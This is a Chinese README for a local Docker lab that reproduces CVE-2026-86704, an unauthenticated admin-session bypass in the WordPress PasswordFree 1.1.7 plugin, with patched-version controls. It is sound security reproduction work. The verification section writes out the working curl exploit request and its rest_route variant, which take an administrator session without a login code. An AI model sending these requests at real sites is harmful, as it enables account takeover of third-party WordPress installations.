# WordPress + PasswordFree 1.1.7 —— 复现镜像 + CVE-2026-86704 复现交付

本目录是交付根目录：一个 WordPress 7.2 + PasswordFree **1.1.7** 的单容器复现镜像（`role=repro`，同时携带
1.1.8 修复版用于对照），以及 CVE-2026-86704（`PasswordFree < 1.1.8` 未认证鉴权绕过：REST 路由
`/wp-json/wp-no-pass/api/user/auth` 的登录码校验可被跳过，攻击者可为任意 `userId`（含管理员）取得会话）的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-86704.md`
- PoC：`poc/cve-2026-86704.py`；证据：`evidence/CVE-2026-86704.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-86704-nvd-candidates.md`（关键词 `passwordfree`，命中 1 = 种子自身，候选 0，未扩张）

## 镜像

- 交付镜像 tag：`wordpress-passwordfree:1.1.7`；digest：`sha256:f4c61e6ccfcfe94b634a5a833f7d6dcf2c2bc065b748a64aa323296753ef2bc1`
- 交付 tar：项目根 `wordpress-passwordfree_1.1.7.tar`（`tar_sha256=bfcfd519f7b95a765f049f89f080298d323d69b7a3d35ca935c3ead235223d9b`，
  `tar_bytes=873564160`，约 834 MiB；校验和以 `MANIFEST.json` 为准，不留 `.tar.sha256`）
- 镜像内容（约 859 MB，单容器全栈）：
  - `debian:bookworm-slim` + `apache2`（mod_php8.2、rewrite、headers）+ PHP 8.2（`php8.2-{mysql,xml,mbstring,curl,gd,zip}`）
  - `mariadb-server` 10.11.19（容器内 `127.0.0.1:3306`，数据目录 `/var/lib/mysql`）
  - WordPress 7.2（wordpress.org `latest.tar.gz`）
  - PasswordFree **1.1.7**（`/opt/passwordfree/1.1.7`，默认启用）与 **1.1.8**（`/opt/passwordfree/1.1.8`，对照用）
- 构建文件与源码分析材料已归档到兄弟目录 `wordpress-passwordfree_1.1.7_build/`（不在交付目录内）。
- 镜像交付 tag 不含私有命名空间前缀；带前缀的本地 tag 由构建者本机决定（私有前缀不在交付件里写出）。

## 导入镜像

```bash
docker load -i wordpress-passwordfree_1.1.7.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^wordpress-passwordfree:1\.1\.7$' | head -1)
echo "$IMG"                                  # wordpress-passwordfree:1.1.7
sha256sum wordpress-passwordfree_1.1.7.tar   # 与 MANIFEST.json 的 image.tar_sha256 对照
```

## 启动

```bash
# 漏洞容器（PasswordFree 1.1.7）
docker run -d --name pf-vuln  -p 127.0.0.1:18093:80 wordpress-passwordfree:1.1.7
# 对照容器（PasswordFree 1.1.8，同一镜像，仅插件版本不同）
docker run -d --name pf-fixed -e PF_PLUGIN_VERSION=1.1.8 -p 127.0.0.1:18094:80 wordpress-passwordfree:1.1.7

# 等就绪（首次约 30–60 秒：mariadb initdb + 建库 + WordPress 安装 + 插件启用）
for i in $(seq 1 40); do
  a=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:18093/wp-json/ || true)
  b=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:18094/wp-json/ || true)
  [ "$a" = "200" ] && [ "$b" = "200" ] && break; sleep 3
done
docker logs pf-vuln 2>&1 | tail -3
```

- 端口：上面的示例是固定映射 `127.0.0.1:18093/18094 -> 80`。若改用 `-P`（每次重新分配宿主端口），
  必须 `docker port pf-vuln` 现查 —— **`-P` 每次的端口都不同**，PoC/报告里的 18093/18094 不再适用。
- 环境变量（可选）：`PF_PLUGIN_VERSION`（默认 `1.1.7`；设 `1.1.8` 装修复版）、`PF_ADMIN_PASS`、`PF_USER_PASS`。
- 站点与默认凭据（实验用弱口令，见安全声明）：
  - 站点标题 `PasswordFree Lab`；管理员 `admin` / `Admin-Passw0rd!2026`（id=1，administrator）
  - 普通用户 `bob` / `Bob-Passw0rd!2026`（id=2，subscriber）
  - 数据库 `wordpress`，用户 `wp` / `wppass`（仅容器内 `127.0.0.1`）
- 数据持久化：数据库在容器内 `/var/lib/mysql`（镜像声明为 `VOLUME`）。**不挂卷删容器即丢数据**；
  同一容器重启复用已安装的库（entrypoint 以数据库为准判断是否已安装，不会重跑安装）。

## 一键验证

```bash
# 漏洞：未认证、不带 code 的请求直接拿到 admin 会话 cookie
curl -s --noproxy '*' -D - -o /dev/null \
  'http://127.0.0.1:18093/wp-json/wp-no-pass/api/user/auth?userId=1' | grep -iE 'HTTP/|location|set-cookie'
#   -> HTTP/1.1 301  Location: http://127.0.0.1:18093/wp-admin/profile.php
#      Set-Cookie: wordpress_logged_in_1e886...=admin%7C...

# 对照（1.1.7 带错误 code）-> 301 回首页，无 Set-Cookie
curl -s --noproxy '*' -D - -o /dev/null \
  'http://127.0.0.1:18093/wp-json/wp-no-pass/api/user/auth?userId=1&code=wrong-code-control' | grep -iE 'HTTP/|location|set-cookie'
# 对照（1.1.8 修复版，同样不带 code）-> 301 回首页，无 Set-Cookie
curl -s --noproxy '*' -D - -o /dev/null \
  'http://127.0.0.1:18094/wp-json/wp-no-pass/api/user/auth?userId=1' | grep -iE 'HTTP/|location|set-cookie'
```

复现 CVE-2026-86704（自包含，重复运行会再发一篇文章，不影响判定）：

```bash
export PF_CONTROL_TARGET=http://127.0.0.1:18094   # 1.1.8 对照容器；不设则跳过 1.1.8 对照项
REPRO_NONCE=manual-nonce-86704 python3 poc/cve-2026-86704.py \
  --target http://127.0.0.1:18093 --control-target http://127.0.0.1:18094
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验 + 回写 MANIFEST（需要 dumpcap/tshark，见插件 preflight）：

```bash
export PF_CONTROL_TARGET=http://127.0.0.1:18094
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-86704.py \
  --project "$PWD" --target http://127.0.0.1:18093 --cve CVE-2026-86704 \
  --capture-filter "tcp port 18093 or tcp port 18094" --iface lo \
  --force --update-manifest
# 末行：REPRO_VERIFY: PASS
```

说明：PoC 开头有 1.0s、结尾有 1.5s 的延时（等 `dumpcap` 附着并让 pcapng 缓冲落盘）；抓包过滤器同时覆盖
18093（1.1.7 漏洞容器）与 18094（1.1.8 对照容器），同一份 PCAP 里既有触发流量，也有修复版的对照拒绝流量。

## 已知现象

- 首次启动约 30–60 秒（mariadb initdb + 建库 + WordPress 安装 + 用户/插件初始化）；日志出现
  `[pf] starting apache` 之后再等几秒 `/wp-json/` 返回 200 才算就绪；健康检查（HEALTHCHECK）以
  `http://127.0.0.1/wp-json/` 为准。
- 容器日志里会出现一行 `sh: 1: /usr/sbin/sendmail: not found`（WordPress 安装时想发通知邮件），**无害**。
- 安装时 `[install] siteurl=http://127.0.0.1` 是 CLI 默认值；`wp-config.php` 里 `WP_HOME`/`WP_SITEURL`
  由请求的 `Host` 头动态推导，所以从 `127.0.0.1:18093` 访问时链接与重定向都用该地址，换端口/主机名也能用。
- `wp-config.php` 里 `WP_HTTP_BLOCK_EXTERNAL=true`（本环境无外网，阻断插件对厂商 NoPass API 的调用）。
  插件是通过 `active_plugins` 选项直接启用的（没有走 activation hook 里的外网激活请求），
  所以后台可能显示"未激活/未同步"类提示；**不影响漏洞路由**。
- 站点使用固定链接 `/wp-json/`（镜像内已放标准 WordPress `.htaccess` 并开 `AllowOverride All` +
  `mod_rewrite`）。若想让站点回到朴素固定链接，`/?rest_route=/wp-no-pass/api/user/auth&userId=1`
  同样能触发（镜像上手工验证过）。
- WordPress 的 REST cookie 认证要求同时带 `X-WP-Nonce`（CSRF 防护），所以 PoC 在拿到会话后先请求
  `/wp-admin/admin-ajax.php?action=rest-nonce` 再访问 `users/1?context=edit` 与发布文章——这不是"绕过失败"，
  是 WP 的正常机制；仅带 cookie 不带 nonce 的 REST 请求会返回 401/403。
- 重复运行 PoC 会不断发布新文章（`post_id` 递增），这是预期行为；站点数据会被改动。
- 扩展检索（`docs/CVE-2026-86704-nvd-candidates.md`）：关键词 `passwordfree` 命中 1 条（即种子自身），
  候选 0 条，未扩张复现。

## 这个环境不展示什么（边界）

- 仅覆盖 **单站点** WordPress；多站点（multisite）分支未测。
- 仅覆盖 PasswordFree **1.1.7**（受影响）与 **1.1.8**（修复对照）；未评估后续版本。
- 插件依赖的厂商云端（NoPass / passwordfree.us）不可达：注册/登录码工作流（`/user/registration`、
  `/user/redirect/code`）在本环境会返回 500，不属于本漏洞路径。
- 该镜像只用于本地复现与对照验证，不模拟真实站点的主题/插件生态、HTTPS、CDN 或 WAF。

## 安全声明

- 默认口令是实验用弱口令（WordPress 管理员 `Admin-Passw0rd!2026`、数据库 `wp/wppass`），
  镜像只用于本地复现；**严禁把容器端口暴露到公网或不可信网络**。
- 本镜像的 WordPress 站点本身带已知未修复的鉴权绕过（PasswordFree 1.1.7），任何能访问端口的人
  都可以拿到管理员会话。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定 |
| `REPORT-CVE-2026-86704.md` | 复现报告（结论 PASS、根因、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `poc/cve-2026-86704.py` | PoC（自包含、可重复运行，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-86704.pcap` | 190 帧真实抓包（lo，filter `tcp port 18093 or tcp port 18094`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-86704-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果（未扩张） |
| `wordpress-passwordfree_1.1.7.tar` | 镜像交付 tar（`docker load -i` 导入） |

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-86704 | PASS | 190 | evidence/CVE-2026-86704.pcap | poc/cve-2026-86704.py | REPORT-CVE-2026-86704.md | unauth GET /wp-json/wp-no-pass/api/user/auth?userId=1 (no code) -> HTTP 301 + wordpress_logged_in_* cookie; session reaches /wp-admin/profile.php (200), users/1?context=edit (administrator, admin@example.test), admin-ajax rest-nonce and publishes post id=8 echoing the run nonce; controls rejected (bogus code, unknown userId, unauthenticated users/1, fixed 1.1.8) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
